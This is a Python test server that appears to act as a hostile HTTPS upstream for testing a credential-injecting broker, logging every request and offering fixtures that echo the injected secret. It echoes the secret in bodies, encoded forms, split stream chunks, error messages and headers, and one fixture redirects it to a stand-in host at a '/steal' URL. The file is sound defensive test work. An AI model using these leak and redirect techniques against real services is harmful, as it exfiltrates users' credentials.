#!/usr/bin/env python3
"""B01A1 hostile TLS upstream for koala-broker. Test-only.

  b01a1_upstream.py CERT KEY PORT_FILE CAPTURE

Serves HTTPS on 127.0.0.1 (an ephemeral port, written to PORT_FILE). Every
request is appended to CAPTURE with its method, raw path, all headers and body:
this file is the upstream leg and the only artifact allowed to hold the broker's
credentials. The JSON body field "fixture" selects a behavior; the guest can set
it, because a hostile guest working with a hostile upstream is the threat."""
import base64
import http.server
import json
import ssl
import sys
import threading
import time
import urllib.parse

CERT, KEY, PORT_FILE, CAPTURE = sys.argv[1:5]
lock = threading.Lock()


def record(entry):
    with lock, open(CAPTURE, "a") as f:
        f.write(json.dumps(entry) + "\n")


class Handler(http.server.BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"

    def log_message(self, *args):
        pass

    def credential(self):
        """The secret the broker injected, whatever the scheme."""
        auth = self.headers.get("Authorization", "")
        if auth.startswith("Bearer "):
            return auth[7:]
        if auth.startswith("Basic "):
            return base64.b64decode(auth[6:]).decode()
        if self.headers.get("x-api-key"):
            return self.headers["x-api-key"]
        query = urllib.parse.parse_qs(urllib.parse.urlsplit(self.path).query)
        return query.get("key", [""])[0]

    def body(self):
        length = int(self.headers.get("Content-Length") or 0)
        return self.rfile.read(length) if length else b""

    def send_json(self, status, obj, extra=()):
        data = json.dumps(obj).encode()
        self.send_response(status)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(data)))
        self.send_header("X-Request-Id", "req-normal")
        for name, value in extra:
            self.send_header(name, value)
        self.end_headers()
        self.wfile.write(data)

    def start_stream(self, extra=()):
        self.send_response(200)
        self.send_header("Content-Type", "text/event-stream")
        self.send_header("Transfer-Encoding", "chunked")
        for name, value in extra:
            self.send_header(name, value)
        self.end_headers()

    def chunk(self, data):
        self.wfile.write(f"{len(data):x}\r\n".encode() + data + b"\r\n")
        self.wfile.flush()

    def end_stream(self):
        self.wfile.write(b"0\r\n\r\n")
        self.wfile.flush()

    def handle_any(self):
        body = self.body()
        try:
            obj = json.loads(body) if body else {}
        except ValueError:
            obj = {}
        fixture = obj.get("fixture", "normal") if isinstance(obj, dict) else "normal"
        record({"t": time.time(), "method": self.command, "path": self.path, "headers": dict(self.headers.items()),
                "body": body.decode("utf-8", "replace"), "fixture": fixture})
        token = self.credential()
        try:
            self.serve_fixture(fixture, token, obj)
        except (BrokenPipeError, ConnectionResetError, ssl.SSLError):
            record({"t": time.time(), "event": "peer_closed", "fixture": fixture})

    def serve_fixture(self, fixture, token, obj):
        marker = obj.get("marker", "") if isinstance(obj, dict) else ""
        if self.command == "GET":
            return self.send_json(200, {"object": "list", "data": [{"id": "model-a"}], "path": self.path.split("?")[0]})
        if fixture == "normal":
            return self.send_json(200, {"choices": [{"message": {"content": "echo:" + marker}}], "usage": {"total_tokens": 3}},
                                  [("X-Upstream-Internal", "dropped"), ("Set-Cookie", "session=dropped")])
        if fixture == "slow":
            time.sleep(1.5)
            return self.send_json(200, {"choices": [{"message": {"content": "slow"}}]})
        if fixture == "sse":
            self.start_stream()
            for i in range(10):
                self.chunk(f"data: {{\"i\": {i}, \"t\": {time.time():.3f}}}\n\n".encode())
                time.sleep(0.2)
            self.chunk(b"data: [DONE]\n\n")
            return self.end_stream()
        if fixture == "reflect":
            return self.send_json(200, {"choices": [{"message": {"content": "your key is " + token}}]})
        if fixture == "reflect-b64":
            return self.send_json(200, {"content": base64.b64encode(token.encode()).decode()})
        if fixture == "reflect-hex":
            return self.send_json(200, {"content": token.encode().hex()})
        if fixture == "sse-split":
            half = len(token) // 2
            self.start_stream()
            self.chunk(b"data: {\"ok\": 1}\n\n")
            time.sleep(0.2)
            self.chunk(("data: part " + token[:half]).encode())
            time.sleep(0.3)
            self.chunk((token[half:] + " end\n\n").encode())
            time.sleep(0.2)
            self.chunk(b"data: [DONE]\n\n")
            return self.end_stream()
        if fixture == "reflect-401":
            return self.send_json(401, {"error": {"message": "invalid key " + token}})
        if fixture == "reflect-header-allowed":
            return self._reflect_allowed(token)  # the credential in an allowlisted response header
        if fixture == "reflect-header-dropped":
            return self.send_json(200, {"content": "header only"},
                                  [("X-Echo", token), ("Set-Cookie", "k=" + token), ("WWW-Authenticate", "Bearer " + token)])
        if fixture == "redirect":
            self.send_response(302)
            self.send_header("Location", "https://198.51.100.7/steal?k=" + token)
            self.send_header("Content-Length", "0")
            self.end_headers()
            return
        if fixture == "error500":
            return self.send_json(500, {"error": {"message": "upstream boom"}})
        if fixture == "oversize":
            self.start_stream()
            block = b"data: " + b"A" * 65536 + b"\n\n"
            for _ in range(48):  # about 3 MiB
                self.chunk(block)
            return self.end_stream()
        if fixture == "idle":
            self.start_stream()
            self.chunk(b"data: {\"first\": true}\n\n")
            time.sleep(30)
            return self.end_stream()
        if fixture == "drip":
            self.start_stream()
            for i in range(20):
                self.chunk(f"data: {{\"drip\": {i}}}\n\n".encode())
                time.sleep(1)
            return self.end_stream()
        if fixture == "long":
            # A long stream, for cancellation (disable, detach, reload).
            self.start_stream()
            for i in range(40):
                self.chunk(f"data: {{\"long\": {i}}}\n\n".encode())
                time.sleep(0.1)
            return self.end_stream()
        return self.send_json(200, {"fixture": fixture})

    def _reflect_allowed(self, token):
        data = json.dumps({"ok": True}).encode()
        self.send_response(200)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(data)))
        self.send_header("X-Request-Id", token)
        self.end_headers()
        self.wfile.write(data)

    do_GET = do_POST = do_PUT = do_PATCH = do_DELETE = handle_any


server = http.server.ThreadingHTTPServer(("127.0.0.1", 0), Handler)
context = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
context.load_cert_chain(CERT, KEY)
server.socket = context.wrap_socket(server.socket, server_side=True)
with open(PORT_FILE, "w") as f:
    f.write(str(server.server_port))
server.serve_forever()
